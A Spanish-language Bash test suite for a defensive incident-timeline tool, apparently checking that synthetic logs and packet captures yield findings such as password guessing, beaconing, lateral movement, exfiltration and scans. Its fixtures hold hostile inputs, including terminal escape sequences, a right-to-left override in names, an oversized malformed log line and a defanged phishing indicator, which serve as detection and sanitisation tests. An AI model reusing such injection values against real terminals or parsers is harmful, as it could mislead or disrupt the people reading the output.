#!/usr/bin/env bash
# JANO: la línea temporal de BLUE. Los registros y capturas son inventados y se
# generan en cada prueba; las direcciones son de documentación (RFC 5737).
_URB() { "$URB_HOME/bin/urb" --no-color "$@"; }
_jano() { _URB jano "$@"; }
_jws() { _URB blue workspace new caso >/dev/null; }
# _ssh FICHERO SEGUNDO Failed|Accepted usuario IP → una línea de auth.log
_ssh() { printf '%s srv sshd[1]: %s password for %s from %s port 4000 ssh2\n' "$(date -u -d "@$(( 1794477600 + $2 ))" +%Y-%m-%dT%H:%M:%S+00:00)" "$3" "$4" "$5" >>"$1"; }

test_jano_login_facts_from_logs() {
    _jws
    assert_contains "$(_jano)" 'Todavía no hay nada que mirar'
    local log="$HOME/auth.log" i out id
    for (( i = 0; i < 12; i++ )); do _ssh "$log" $(( i * 2 )) Failed root 203.0.113.9; done
    _ssh "$log" 30 Accepted root 203.0.113.9
    # Un despiste y un acceso normal no llaman la atención
    _ssh "$log" 4000 Failed ana 10.0.0.5
    _ssh "$log" 4010 Accepted ana 10.0.0.5
    _ssh "$log" 4020 Accepted ana 10.0.0.5
    printf 'ruido ilegible\n' >>"$log"
    _URB blue ingest linux "$log" >/dev/null
    out="$(_jano --texto)"
    assert_contains "$out" '10:00:00 ! H-001  12 accesos fallidos a srv desde 203.0.113.9 (root)  [LOG]'
    assert_contains "$out" '10:00:30 ! H-002  root inicia sesión en srv desde 203.0.113.9 tras 12 fallos'
    assert_contains "$out" 'podría ser: acceso con contraseña adivinada (3 indicios)'
    assert_contains "$out" 'o también: la persona se equivocó'
    assert_contains "$out" '11:06:40   H-003  ana no consigue entrar en srv desde 10.0.0.5'
    assert_contains "$out" 'ana inicia sesión en srv desde 10.0.0.5 (2 veces)'
    assert_contains "$out" '1 línea sin leer'
    assert_contains "$out" '1 hueco sin nada'
    # Las tres formas dan lo mismo, y repetir no cambia nada
    assert_eq "$(_URB blue timeline --texto)" "$out"
    assert_eq "$(_URB jan --texto)" "$out"
    # El detalle vuelve al registro original
    out="$(_jano h-2)"
    assert_contains "$out" '12 fallos desde el mismo sitio en los 30 s anteriores'
    assert_contains "$out" 'viene de fuera de la red interna'
    assert_contains "$out" 'Sale de 13 registros'
    assert_contains "$out" '(auth.log:1)'
    assert_contains "$(_jano --texto --filtro ANA)" '2 hechos'
    assert_contains "$(_jano --texto --tz +01:00)" '11:00:00 ! H-001'
    # Con más datos, los hechos anteriores conservan su número
    _ssh "$HOME/otro.log" -3600 Accepted eva 10.0.0.7
    _URB blue ingest linux "$HOME/otro.log" >/dev/null
    out="$(_jano --texto)"
    assert_contains "$out" 'H-005  eva inicia sesión en srv'
    assert_contains "$out" 'H-001  12 accesos fallidos'
    assert_status 1 _jano H-099
    assert_status 2 _jano nada
    assert_status 2 _jano H-001 H-002
}

test_jano_limits_file_and_untimed_events() {
    _jws
    local log="$HOME/auth.log" i conf="$XDG_CONFIG_HOME/urb-tools/jano.conf"
    for (( i = 0; i < 4; i++ )); do _ssh "$log" $(( i * 60 )) Failed ana 10.0.0.5; done
    printf 'Nov 12 10:15:00 srv sshd[3]: Failed password for ana from 10.0.0.5 port 1 ssh2\n' >>"$log"
    _URB blue ingest linux "$log" >/dev/null
    local out; out="$(_jano --texto)"
    assert_contains "$out" 'H-001  4 accesos fallidos'
    assert_not_contains "$out" '!'
    # Sin año ni zona no se sabe cuándo fue: se dice, no se coloca a ojo
    assert_contains "$out" '1 línea sin hora fiable'
    mkdir -p "${conf%/*}"; printf 'FALLOS_ACCESO="3"\n' >"$conf"
    assert_contains "$(_jano --texto)" '! H-001  4 accesos fallidos'
    printf 'FALLO_ACCESO="3"\n' >"$conf"
    assert_contains "$(_jano --texto 2>&1)" 'no existe el límite FALLO_ACCESO'
    printf 'FALLOS_ACCESO="muchos"\n' >"$conf"
    assert_contains "$(_jano --texto 2>&1)" 'límite no válido'
    assert_contains "$(URB_PYTHON=/nonexistent _jano 2>&1)" 'necesita python3'
}

test_jano_strips_terminal_controls() {
    _jws
    printf 'Timestamp,EventID,Host,User,IP,Message\n2026-11-12T10:00:00Z,4624,PC\033]0;x\007,ma\033[31mria,10.0.0.5,hola\033[2J\n' >"$HOME/w.csv"
    _URB blue ingest windows "$HOME/w.csv" >/dev/null
    assert_not_contains "$(_jano --texto; _jano H-001)" $'\033'
}

test_jano_own_lists() {
    _jws
    local log="$HOME/auth.log" list="$HOME/lista.csv" i out
    for (( i = 0; i < 6; i++ )); do _ssh "$log" $(( i * 2 )) Failed root 203.0.113.9; done
    _ssh "$log" 60 Accepted ana 198.51.100.40
    _ssh "$log" 90 Accepted eva 10.0.0.7
    _URB blue ingest linux "$log" >/dev/null
    printf '%s\n' '# mi lista' 'indicador,nota' '203.0.113.9,visto en marzo' '198.51.100.32/27,red alquilada' \
        'hxxps://malo[.]example/ruta,phishing' '*.otro.example,' 'esto no vale,' >"$list"
    assert_contains "$(_URB blue iocs add "$list")" 'L-001 imported: 4 entries, 2 skipped'
    assert_contains "$(_URB blue iocs add "$list")" 'already imported'
    out="$(_jano --texto)"
    assert_contains "$out" '203.0.113.9, en tu lista, intenta entrar en srv, 6 veces'
    assert_contains "$out" '198.51.100.40, en tu lista, entra en srv'
    assert_not_contains "$out" '10.0.0.7, en tu lista'
    assert_contains "$(_jano "$(grep -o 'H-[0-9]*  198' <<<"$out" | cut -c1-5)")" 'es de 198.51.100.32/27, que está en lista.csv, importada el'
    # Sin la lista, sus hechos desaparecen
    assert_status 0 _URB blue iocs remove L-001
    assert_not_contains "$(_jano --texto)" 'en tu lista'
    printf 'nada\n' >"$HOME/vacia.txt"; assert_status 1 _URB blue iocs add "$HOME/vacia.txt"
}

test_jano_list_formats() {
    python3 -B - "$URB_HOME" <<'P' || _fail 'list formats'
import sys
sys.path.insert(0, sys.argv[1] + "/lib")
from blue_iocs import classify, read_list
for text, want in {"1.2.3.4": ("ip", "1.2.3.4"), "1.2.3.4:443": ("ip", "1.2.3.4"), "http://1.2.3.4/x": ("ip", "1.2.3.4"),
                   "10.0.0.0/8": ("net", "10.0.0.0/8"), "1.2.3.4/32": ("ip", "1.2.3.4"), "2001:db8::1": ("ip", "2001:db8::1"),
                   "[2001:db8::1]": ("ip", "2001:db8::1"), "Malo[.]Example": ("domain", "malo.example"),
                   "españa.example": ("domain", "xn--espaa-rta.example"), "indicador": None, "a b.com": None, "": None, "..": None}.items():
    assert classify(text) == want, (text, classify(text))
assert read_list(b"a.example;1.2.3.4;nota\n")[0] == {"a.example": ("domain", "1.2.3.4 \u00b7 nota")}
P
}

# --- Capturas: las escribe lib/demo_captures.py y las lee el tshark real ---------
_tshark() { command -v tshark >/dev/null || { echo '    (sin tshark: prueba omitida)' >&2; return 1; }; }
_captura() { python3 -B "$URB_HOME/lib/demo_captures.py" "$1" "$HOME/$1.pcap" && _URB blue ingest pcap "$HOME/$1.pcap" "${@:2}"; }
# Hechos visibles: hora, llamada de atención y frase, sin números ni cabeceras
_hechos() { _jano --texto "$@" | sed -nE 's/^[ *]([0-9:]{8}) (.) H-[0-9]+  (.*)$/\1 \2 \3/p; s/^ +↳ (podría ser: .*)$/  \1/p'; }

test_jano_capture_incident_expected_facts() {
    _tshark || return 0
    _jws; assert_contains "$(_captura incidente)" 'rejected=0'
    assert_eq "$(_hechos)" "10:00:05   PC-07 navega por 11 sitios (sitio0.example, sitio1.example, sitio11.example y 8 más): recibe 2,1 MB y envía 153 KB  [PCAP]
10:00:05   PC-08 navega por 12 sitios (sitio0.example, sitio1.example, sitio10.example y 9 más): recibe 2,8 MB y envía 200 KB  [PCAP]
10:05:00   PC-07 conecta con 10.0.0.20:9100, 2 veces, primera vez  [PCAP]
10:11:40   PC-08 conecta con 10.0.0.10:445, primera vez  [PCAP]
10:14:02 ! PC-07 pregunta por actualiza-app.example, primera vez  [DNS]
10:14:03 ! PC-07 conecta con actualiza-app.example:443 cada 60 s, 41 veces  [PCAP]
  podría ser: un programa que llama a su servidor (3 indicios)
10:33:20 ! PC-07 abre SMB en 3 equipos con los que antes no hablaba (10.0.0.30, 10.0.0.31, 10.0.0.32)  [PCAP]
  podría ser: movimiento entre equipos (2 indicios)
10:55:00 ! PC-07 envía 12 MB a actualiza-app.example  [PCAP]
  podría ser: salida de datos (3 indicios)"
    local id out; id="$(_jano --texto --filtro 'salida de datos' | grep -o 'H-[0-9]*')"
    out="$(_jano "$id")"
    assert_contains "$out" 'veces lo que envía de media a los demás sitios'
    assert_contains "$out" 'es el mismo destino que lo repite cada 60 s'
    assert_contains "$out" 'incidente.pcap, paquete'
    assert_contains "$(_jano --texto)" '60 paquetes sin clasificar (arp 60)'
    # El ruido está escondido, no borrado
    assert_contains "$(_hechos --todo)" 'PC-07 (10.0.0.5) aparece por primera vez'
    # Con el destino en tu lista, lo dice y suma un indicio
    printf 'actualiza-app.example\n203.0.113.45\n' >"$HOME/lista.txt"; _URB blue iocs add "$HOME/lista.txt" >/dev/null
    out="$(_hechos)"
    assert_contains "$out" 'PC-07 pregunta por actualiza-app.example, en tu lista'
    assert_contains "$out" 'llama a su servidor (4 indicios)'
}

test_jano_capture_normal_traffic_marks_nothing() {
    _tshark || return 0
    _jws; _captura normal >/dev/null
    local out; out="$(_hechos)"
    assert_eq "$(wc -l <<<"$out")" 4
    assert_not_contains "$out" '!'
    assert_not_contains "$out" 'podría'
}

# Reproduce lo que fallaba con dos capturas reales de incidentes
test_jano_capture_lessons_from_real_incidents() {
    _tshark || return 0
    _jws; _captura balizas >/dev/null
    local out; out="$(_hechos)"
    assert_eq "$out" "10:00:02   10.0.0.5 conecta con 10.0.0.2:88  [PCAP]
10:00:20 ! 10.0.0.5 conecta con 203.0.113.85:443 cada 60 s, 40 veces  [PCAP]
  podría ser: un programa que llama a su servidor (4 indicios)
10:01:10 ! 10.0.0.5 pregunta por telemetria.example, primera vez  [DNS]
10:01:11 ! 10.0.0.5 conecta con telemetria.example:443 cada 5 min, 9 veces  [PCAP]
10:01:41   10.0.0.5 navega por 1 sitio (certificados.example): recibe 939 bytes y envía 77 bytes  [PCAP]
10:03:20   10.0.0.5 conecta con 10.0.0.2:49668  [PCAP]"
    out="$(_jano "$(_jano --texto --filtro 'cada 60' | grep -o 'H-[0-9]*')")"
    assert_contains "$out" 'va directo a una IP, sin nombre de dominio'
    assert_contains "$out" 'habla sin cifrar'
}

test_jano_capture_scans() {
    _tshark || return 0
    _jws; _captura escaneo >/dev/null
    local out; out="$(_hechos)"
    assert_contains "$out" '10:00:05 ! 203.0.113.9 prueba 200 puertos de 10.0.0.5 en 4 s (2 abiertos: 22, 80)'
    assert_contains "$out" '10:01:40 ! 10.0.0.66 busca equipos por el puerto 445: prueba 59 en 6 s y contestan 2'
    assert_contains "$out" '10:03:20   10.0.0.7 intenta conectar, sin respuesta, con 198.51.100.7 por 90 puertos'
    assert_contains "$(_jano "$(_jano --texto --filtro '200 puertos' | grep -o 'H-[0-9]*')")" 'después conecta con el puerto 22'
    assert_eq "$(grep -c '!' <<<"$out")" 2
}

test_jano_capture_web_and_secrets() {
    _tshark || return 0
    _jws; _captura web >/dev/null
    local out; out="$(_hechos)"
    assert_contains "$out" '! 203.0.113.9 prueba 80 páginas de web.example en 8 s y 79 dan error'
    assert_contains "$out" '! 203.0.113.9 envía datos a /login de web.example 11 veces'
    assert_contains "$out" '! 203.0.113.9 parece que entra en /login de web.example tras 11 intentos'
    out="$(_jano "$(_jano --texto --filtro 'parece que entra' | grep -o 'H-[0-9]*')")"
    assert_contains "$out" 'la respuesta es distinta: 302 a /panel?sid, cuando antes era 302 a /login?error'
    # Ni contraseñas ni valores de parámetros llegan a la base
    assert_fail grep -qE 'Secreta|secreto|abcdef|pass=' "$HOME/urb-blue/caso/blue.sqlite3"
}

test_jano_capture_range_large_and_repeat() {
    _tshark || return 0
    local out conf="$XDG_CONFIG_HOME/urb-tools/jano.conf"; mkdir -p "${conf%/*}"
    _jws; _captura incidente --ip 10.0.0.6 --from 2026-11-12T11:10 --to 2026-11-12T11:20 --tz +01:00 >/dev/null
    out="$(_jano --texto)"
    assert_contains "$out" 'solo 10.0.0.6, desde 12/11/2026 10:10:00 hasta 12/11/2026 10:20:00 UTC'
    assert_not_contains "$out" 'PC-07 conecta'
    # El mismo fichero con otro tramo no se mezcla con el anterior
    assert_contains "$(_captura incidente 2>&1)" 'different kind, range'
    assert_contains "$(_captura incidente --from ayer 2>&1)" 'hora no válida'
    # Misma captura y misma versión, mismos hechos
    _URB blue workspace new a >/dev/null; _captura web >/dev/null; out="$(_jano --texto --todo)"
    _URB blue workspace new b >/dev/null; _captura web >/dev/null
    assert_eq "$(_jano --texto --todo)" "$out"
    # Grande: avisa y no empieza sin que se elija
    printf 'PCAP_AVISO_MEGAS="1"\n' >"$conf"
    _URB blue workspace new c >/dev/null
    assert_contains "$(_captura normal </dev/null 2>&1)" 'La captura ocupa 6 MB'
    assert_contains "$(_captura normal --whole)" 'imported'
}

test_jano_capture_errors() {
    local bin="$HOME/bin" out conf="$XDG_CONFIG_HOME/urb-tools/jano.conf"; mkdir -p "$bin" "${conf%/*}"
    _jws; python3 -B "$URB_HOME/lib/demo_captures.py" web "$HOME/web.pcap"
    assert_contains "$(URB_TSHARK=/nonexistent _URB blue ingest pcap "$HOME/web.pcap" 2>&1)" 'hace falta tshark'
    # Sin tshark, los registros siguen funcionando
    _ssh "$HOME/auth.log" 0 Accepted ana 10.0.0.5
    URB_TSHARK=/nonexistent _URB blue ingest linux "$HOME/auth.log" >/dev/null
    assert_contains "$(URB_TSHARK=/nonexistent _jano --texto)" 'ana inicia sesión en srv'
    # Un tshark que no acaba se corta y no deja nada a medias
    printf '#!/bin/sh\n[ "$2" = --version ] || exec sleep 60\n' >"$bin/tshark"; chmod +x "$bin/tshark"
    printf 'TSHARK_SEGUNDOS="1"\n' >"$conf"
    out="$(URB_TSHARK="$bin/tshark" _URB blue ingest pcap "$HOME/web.pcap" 2>&1)"
    assert_contains "$out" 'ha pasado de 1 segundos'
    assert_not_contains "$(_URB blue sources)" 'pcap'
    assert_fail pgrep -f "$bin/tshark"
    _tshark || return 0
    rm -f -- "$conf"      # el límite de 1 segundo era solo para lo anterior
    # Cortada a mitad: se usa lo legible y se dice
    head -c 40000 "$HOME/web.pcap" >"$HOME/cortada.pcap"
    assert_status 0 _URB blue ingest pcap "$HOME/cortada.pcap"
    assert_contains "$(_jano --texto)" 'captura cortada o dañada'
    printf 'esto no es una captura\n' >"$HOME/falsa.pcap"
    assert_contains "$(_URB blue ingest pcap "$HOME/falsa.pcap" 2>&1)" 'no ha podido leer la captura'
}

test_jano_web_log() {
    _jws
    local out i; python3 -B "$URB_HOME/lib/demo_captures.py" registro "$HOME/access.log" 0
    printf 'basura\n203.0.113.7 - - [99/Nov/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 1\n' >>"$HOME/access.log"
    printf '%s\n' 'web.example:443 2001:db8::7 - eva [12/Nov/2026:12:00:00 +0100] "GET /a?clave=oculto HTTP/2.0" 200 5' \
        '203.0.113.7 - - [12/Nov/2026:11:00:00 +0000] "\x16\x03\x01" 400 226 "-" "-"' >>"$HOME/access.log"
    assert_contains "$(_URB blue ingest web "$HOME/access.log" --host web.example)" 'accepted=99, rejected=1'
    out="$(_hechos)"
    assert_contains "$out" '10:00:05 ! 203.0.113.9 prueba 80 páginas de web.example en 7 s y 79 dan error  [WEB]'
    # Con solo el registro, 302 y 302 son iguales: no se deduce ningún acceso
    assert_contains "$out" '10:01:00 ! 203.0.113.9 envía datos a /login de web.example 12 veces'
    assert_not_contains "$out" 'parece que entra'
    assert_contains "$out" '11:00:00   2001:db8::7 pide /a?clave a web.example (200)'
    assert_contains "$out" '(petición ilegible)'
    # Un día que no existe no se coloca a ojo en la línea temporal
    assert_contains "$(_jano --texto)" '1 línea sin hora fiable'
    assert_fail grep -qE 'oculto|secreto' "$HOME/urb-blue/caso/blue.sqlite3"
    assert_status 1 _URB blue ingest linux "$HOME/auth.log" --host x
}

test_jano_clock_and_joined_sources() {
    _tshark || return 0
    _jws; local out
    python3 -B "$URB_HOME/lib/demo_captures.py" registro "$HOME/access.log" -125
    _captura web >/dev/null; _URB blue ingest web "$HOME/access.log" >/dev/null
    out="$(_jano --texto)"
    assert_contains "$out" 'el reloj de SRC-002 parece ir 125 s atrasado: así coinciden'
    assert_contains "$out" 'urb jano reloj SRC-002 aplica'
    assert_not_contains "$out" 'WEB+PCAP'
    assert_contains "$(_jano reloj SRC-002 aplica)" 'La hora original no cambia'
    out="$(_hechos)"
    # Unidas: cada hecho una sola vez, y lo que solo está en el registro también
    assert_contains "$out" '10:00:05 ! 203.0.113.9 prueba 80 páginas de web.example en 8 s y 79 dan error  [WEB+PCAP]'
    assert_eq "$(grep -c 'prueba 80 páginas' <<<"$out")" 1
    assert_contains "$out" 'parece que entra en /login de web.example tras 11 intentos  [WEB+PCAP]'
    assert_contains "$out" '10:15:00   10.0.0.9 pide /ayuda a web.example (200)  [WEB]'
    assert_not_contains "$(_jano --texto)" 'parece ir'
    assert_contains "$(_jano historial)" 'reloj de SRC-002: de +0 a +125 s'
    assert_contains "$(_URB blue events --ip 10.0.0.9)" '2026-11-12T10:12:55'
    assert_status 0 _jano reloj SRC-002 0
    assert_contains "$(_jano --texto)" 'parece ir'
    assert_status 1 _jano reloj SRC-002 mucho
    # Lo mismo desde la pantalla, siempre con confirmación
    if command -v tmux >/dev/null; then
        _jopen 80 24; _jwait 'SRC-002 va 125 s atrasado respecto a la captura · r lo corrige'
        _jkeys r; _jwait '¿Mover SRC-002 +125 s?'; _jkeys n Enter; _jwait 'El reloj no se ha tocado'
        _jkeys r; _jwait '¿Mover'; _jkeys s Enter; _jwait 'ajustado a +125 s'; _jwait 'WEB+PCAP'
        _jclose; assert_status 0 _jano reloj SRC-002 0
    fi
    assert_status 1 _jano reloj SRC-001 aplica
}

test_jano_names() {
    _jws; _ssh "$HOME/auth.log" 0 Accepted ana 10.0.0.5
    _URB blue ingest linux "$HOME/auth.log" >/dev/null
    assert_status 0 _jano nombra 10.0.0.5 PC-ANA
    assert_contains "$(_jano --texto)" 'ana inicia sesión en srv desde PC-ANA'
    assert_contains "$(_jano nombra)" '10.0.0.5  PC-ANA  (puesto a mano)'
    assert_status 0 _jano nombra 10.0.0.5
    assert_contains "$(_jano --texto)" 'desde 10.0.0.5'
    assert_status 1 _jano nombra nadie X
}

test_jano_case_story_and_decisions() {
    _jws; local i out file; local -a files
    for (( i = 0; i < 6; i++ )); do _ssh "$HOME/auth.log" $(( i * 2 )) Failed root 203.0.113.9; done
    _ssh "$HOME/auth.log" 30 Accepted root 203.0.113.9
    printf 'Timestamp,EventID,Host,User,IP,Message\n2026-11-12T10:05:00Z,4624,PC,ana,10.0.0.5,"dos\nlíneas"\n2026-11-12T12:05:00Z,4624,PC,eva,10.0.0.6,una\n' >"$HOME/w.csv"
    _URB blue ingest linux "$HOME/auth.log" >/dev/null; _URB blue ingest windows "$HOME/w.csv" >/dev/null
    assert_contains "$(_jano marca H-001 2>&1)" 'no hay ningún caso abierto'
    _URB blue cases new 'Acceso raro *1*' >/dev/null
    assert_contains "$(_jano marca H-002)" 'marcado en C-001'
    assert_contains "$(_jano acepta H-001 2>&1)" 'no tiene ninguna sugerencia'
    assert_status 2 _jano descarta H-002
    assert_status 0 _jano acepta H-002
    assert_contains "$(_jano marca H-003)" 'marcado en C-001'
    assert_contains "$(_jano marca H-003)" 'deja de estar marcado'
    assert_contains "$(_URB blue cases show C-001)" 'H-002 «podría ser acceso con contraseña adivinada» aceptada como hipótesis'
    assert_contains "$(_jano H-003 --todo)" 'dos líneas'
    # Evidencia: el hecho y sus líneas tal cual, en solo lectura y con huella
    assert_contains "$(_jano evidencia H-002)" 'H-002.md, H-002-SRC-001.log'
    files=("$HOME"/urb-blue/caso/evidence/*.evidence); assert_eq "${#files[@]}" 2
    out="$(cat "${files[@]}")"
    assert_contains "$out" "$(cat "$HOME/auth.log")"
    assert_contains "$out" "SHA-256 \`$(sha256sum <"$HOME/auth.log" | cut -d' ' -f1)\`"
    assert_eq "$(stat -c %a "${files[0]}")" 400
    # Historia: lo marcado, la hipótesis aceptada y nada más
    out="$(_jano exporta)"; file="${out##* en }"; out="$(cat "$file")"
    assert_contains "$out" '# C-001 · Acceso raro \*1\*'
    assert_contains "$out" '**12/11/2026 10:00:30** root inicia sesión en srv desde 203.0.113.9 tras 6 fallos (H-002, LOG)'
    assert_contains "$out" '## Hipótesis'
    assert_contains "$out" 'Otra explicación: la persona se equivocó'
    assert_not_contains "$out" 'ana inicia'
    assert_status 0 _jano exporta
    assert_status 0 _jano exporta --output "$HOME/h.md"
    assert_contains "$(_jano exporta --output "$HOME/h.md" 2>&1)" 'ya existe'
    # Descartada: el hecho sigue, la sugerencia no, y el informe tampoco la lleva
    assert_status 0 _jano descarta H-002 'era ana con el teclado en otro idioma'
    assert_not_contains "$(_jano --texto)" 'podría ser'
    assert_not_contains "$(_jano exporta --output "$HOME/h2.md" >/dev/null; cat "$HOME/h2.md")" 'Hipótesis'
    # Lo que has usado no se pierde aunque cambien los límites
    mkdir -p "$XDG_CONFIG_HOME/urb-tools"; printf 'FALLOS_ACCESO="50"\n' >"$XDG_CONFIG_HOME/urb-tools/jano.conf"
    assert_contains "$(_jano --texto)" 'H-002  root inicia sesión en srv desde 203.0.113.9 tras 6 fallos  [LOG]  (ya no sale'
}

test_jano_capture_evidence_and_wireshark() {
    _tshark || return 0
    _jws; _captura escaneo >/dev/null; _URB blue cases new caso >/dev/null
    local id file bin="$HOME/bin"
    id="$(_jano --texto --filtro '200 puertos' | grep -o 'H-[0-9]*')"
    assert_contains "$(_jano evidencia "$id")" "$id-SRC-001.pcapng"
    for file in "$HOME"/urb-blue/caso/evidence/*.evidence; do
        [[ "$(head -c 4 "$file" | od -An -tx1 | tr -d ' ')" == 0a0d0d0a ]] || continue
        assert_eq "$(tshark -r "$file" 2>/dev/null | wc -l)" 402
    done
    assert_contains "$(_jano "$id" --todo)" '[RST, ACK]'
    mkdir -p "$bin"; printf '#!/bin/sh\nprintf "%%s\\n" "$@" >"$HOME/args"\n' >"$bin/wireshark"; chmod +x "$bin/wireshark"
    assert_contains "$(env -u DISPLAY -u WAYLAND_DISPLAY URB_WIRESHARK="$bin/wireshark" "$URB_HOME/bin/urb" jano wireshark "$id" 2>&1)" 'necesita un escritorio'
    assert_contains "$(DISPLAY=:9 URB_WIRESHARK="$bin/wireshark" _jano wireshark "$id")" 'se abre en el paquete 1 de escaneo.pcap'
    for _ in 1 2 3 4 5 6 7 8 9 10; do [[ -s "$HOME/args" ]] && break; sleep 0.2; done
    assert_contains "$(cat "$HOME/args")" 'tcp.stream in {0,1,2'
    # Una copia alterada no sirve como evidencia
    file=("$HOME"/urb-blue/caso/sources/*.source); chmod u+w "${file[0]}"; printf x >>"${file[0]}"
    assert_contains "$(_jano evidencia "$id" 2>&1)" 'no coincide con su huella'
}

# --- La pantalla, en un tmux propio ------------------------------------------------------
_jkeys() { tmux -L "$JSOCK" send-keys "$@"; }
_jshot() { tmux -L "$JSOCK" capture-pane -p; }
_jwait() {
    local n
    for (( n = 0; n < 60; n++ )); do [[ "$(_jshot)" == *"$1"* ]] && return 0; sleep 0.1; done
    _fail "no sale «$1» en:"$'\n'"$(_jshot)"; return 1
}
# _jopen ANCHO ALTO [orden]
_jopen() {
    JSOCK="urbjano$$"
    LANG=C.UTF-8 LC_ALL=C.UTF-8 tmux -L "$JSOCK" -f /dev/null new-session -d -x "$1" -y "$2" "PS1='listo> ' bash --norc --noprofile"
    _jwait 'listo>' || return 1
    _jkeys "clear; ${3:-$URB_HOME/bin/urb jano}; echo \"fin=\$?\"" Enter
}
_jclose() { tmux -L "$JSOCK" kill-server 2>/dev/null; }

test_jano_screen_reviews_a_case() {
    command -v tmux >/dev/null || return 0
    _jws; local i
    for (( i = 0; i < 6; i++ )); do _ssh "$HOME/auth.log" $(( i * 2 )) Failed root 203.0.113.9; done
    _ssh "$HOME/auth.log" 30 Accepted root 203.0.113.9; _ssh "$HOME/auth.log" 4000 Accepted ana 10.0.0.5
    _URB blue ingest linux "$HOME/auth.log" >/dev/null
    _jopen 80 24
    _jwait '8 registros → 3 hechos'; _jwait 'q salir'
    _jkeys Down; _jwait '2/3'; _jwait '↳ o también: la persona se equivocó'
    _jkeys Enter; _jwait 'Originales:'; _jkeys End; _jwait '7: '; _jwait 'Accepted password for root'
    _jkeys q; _jwait 'Wireshark'
    # Sin caso, lo crea aquí mismo; con Esc no guarda nada
    _jkeys m; _jwait 'Título para crear uno'; _jkeys Escape; _jwait 'Sin caso no se guarda nada'
    _jkeys m; _jwait 'Título para crear uno'; _jkeys -l 'Acceso raro ñ'; _jkeys Enter
    _jwait 'H-002 marcado en C-001'; _jwait 'C-001 · Acceso raro ñ'
    _jkeys a; _jwait 'aceptada'
    _jkeys w; _jwait 'sale de registros, no de una captura'
    _jkeys e; _jwait 'Guardado en C-001: H-002.md'
    _jkeys x; _jwait 'Por qué la descartas'; _jkeys -l 'era ana'; _jkeys Enter; _jwait '↳ descartada: era ana'
    _jkeys s; _jwait 'Historia guardada en'
    _jkeys /; _jwait 'Filtrar:'; _jkeys -l ana; _jkeys Enter; _jwait '1/1 · filtro: ana'
    _jkeys '?'; _jwait 'más deprisa'; _jkeys End; _jwait 'Que algo no salga'; _jkeys Escape; _jwait 'filtro: ana'
    # Al salir, la terminal queda como estaba
    _jkeys q; _jwait 'fin=0'
    assert_not_contains "$(_jshot)" 'JANO'
    _jkeys 'echo hola' Enter; _jwait 'hola'
    _jclose
    assert_contains "$(_URB blue cases show C-001)" 'descartada: era ana'
}

test_jano_screen_interrupt_small_and_ascii() {
    command -v tmux >/dev/null || return 0
    _jws; _ssh "$HOME/auth.log" 0 Accepted ana 10.0.0.5
    _jopen 80 24; _jwait 'Todavía no hay nada que mirar'
    _jkeys C-c; _jwait 'fin=130'
    _URB blue ingest linux "$HOME/auth.log" >/dev/null
    _jkeys "clear; URB_ASCII=1 $URB_HOME/bin/urb --no-color jano; echo \"fin=\$?\"" Enter
    _jwait 'ana inicia sesion en srv'; assert_not_contains "$(_jshot)" '▸'
    # Pequeña no se rompe, y al agrandarla vuelve
    tmux -L "$JSOCK" resize-window -x 40 -y 10; _jwait 'Agranda la terminal'
    tmux -L "$JSOCK" resize-window -x 100 -y 30; _jwait 'ana inicia sesion'
    pkill -TERM -f "lib/jano.py" -u "$(id -u)" --parent "$(pgrep -f "$URB_HOME/bin/urb.*jano" | head -1)"
    _jwait 'fin=143'
    _jkeys 'echo hola' Enter; _jwait 'hola'
    _jclose
}

test_jano_completion_and_context() {
    command -v zsh >/dev/null || return 0
    _jws; _ssh "$HOME/auth.log" 0 Accepted ana 10.0.0.5; _URB blue ingest linux "$HOME/auth.log" >/dev/null
    # La función real del .zshrc, con compadd sustituido
    sed -n '/^    _urb_jano_words() {/,/^    }/p' "$URB_HOME/godmode/zsh/.zshrc" >"$HOME/f.zsh"
    assert_contains "$(zsh -fc 'source "$HOME/f.zsh"; compadd() { print -r -- "$@"; }; words=(urb jano marca ""); CURRENT=4; _urb_jano_words 3')" '-- H-001'
    assert_contains "$(zsh -fc 'source "$HOME/f.zsh"; compadd() { print -r -- "$@"; }; words=(urb blue jano reloj ""); CURRENT=5; _urb_jano_words 4')" '-- SRC-001'
    assert_contains "$(zsh -fc 'source "$HOME/f.zsh"; compadd() { print -r -- "$@"; }; words=(jano ""); CURRENT=2; _urb_jano_words 2')" 'marca normal regla acepta'
}

test_jano_hostile_names_and_volume() {
    # Un nombre puesto por quien ataca no rompe nada ni mueve el terminal
    _jws; python3 -B - "$URB_HOME" "$HOME" <<'P' || _fail 'hostile names or volume'
import sys, time, types
root, home = sys.argv[1:]
sys.path[:0] = [root + "/lib", root + "/tests/fixtures"]
import demo_captures as capturas
c = capturas.Capture()
for n in range(12):
    c.tcp(n, "10.0.0.5", f"198.51.100.{n + 1}", 8000 + n, [(">", capturas.hello(f"a|b|{n}\x1b]0;x\x07\u202egpj.example")), ("<", b"x" * 50)])
c.save(home + "/h.pcap")
# Volumen: 30.000 puertos y 5.000 conexiones no pueden tardar minutos
from jano_limits import read_limits
from jano_facts import Context
from jano_net import network
def conn(n, t, ip, dst, dport, state):
    return types.SimpleNamespace(app="", login="", notice="", id=n, t=t, end=t, type="conn", label="PCAP", ip=ip, dst=dst, dport=dport, proto="tcp", name="", state=state, source=1,
                                 stream=f"tcp:{n}", out=0, back=0, result="", host="")
events = [conn(n, n * 0.01, "203.0.113.9", "10.0.0.5", n + 1, "rechazada") for n in range(30000)]
import random
times = sorted(random.Random(1).uniform(400, 9000) for _ in range(5000))
events += [conn(30000 + n, t, f"203.0.113.{n * 7919 % 200}", "10.0.0.5", 443, "abierta") for n, t in enumerate(times)]
start = time.monotonic()
facts = network(events, Context(read_limits()))
assert time.monotonic() - start < 15, time.monotonic() - start
assert any("prueba 30.000 puertos" in f.text for f in facts)
assert any("recibe conexiones de 200 direcciones de fuera" in f.text for f in facts)
P
    # Una línea enorme y malintencionada tampoco bloquea la importación
    python3 -c 'print("1.2.3.4 - " + "a [" * 200000)' >"$HOME/mala.log"
    printf '1.2.3.4 - - [12/Nov/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 1\n' >>"$HOME/mala.log"
    assert_contains "$(timeout 20 "$URB_HOME/bin/urb" blue ingest web "$HOME/mala.log")" 'accepted=1, rejected=1'
    _tshark || return 0
    _URB blue ingest pcap "$HOME/h.pcap" >/dev/null
    assert_contains "$(_jano --texto)" 'a|b|0'
    assert_not_contains "$(_jano --texto --todo)" $'\033'
    assert_not_contains "$(_jano --texto --todo)" $'\u202e'
}

# Lo que se hace después de entrar: sudo, cuentas, grupos, cron y su
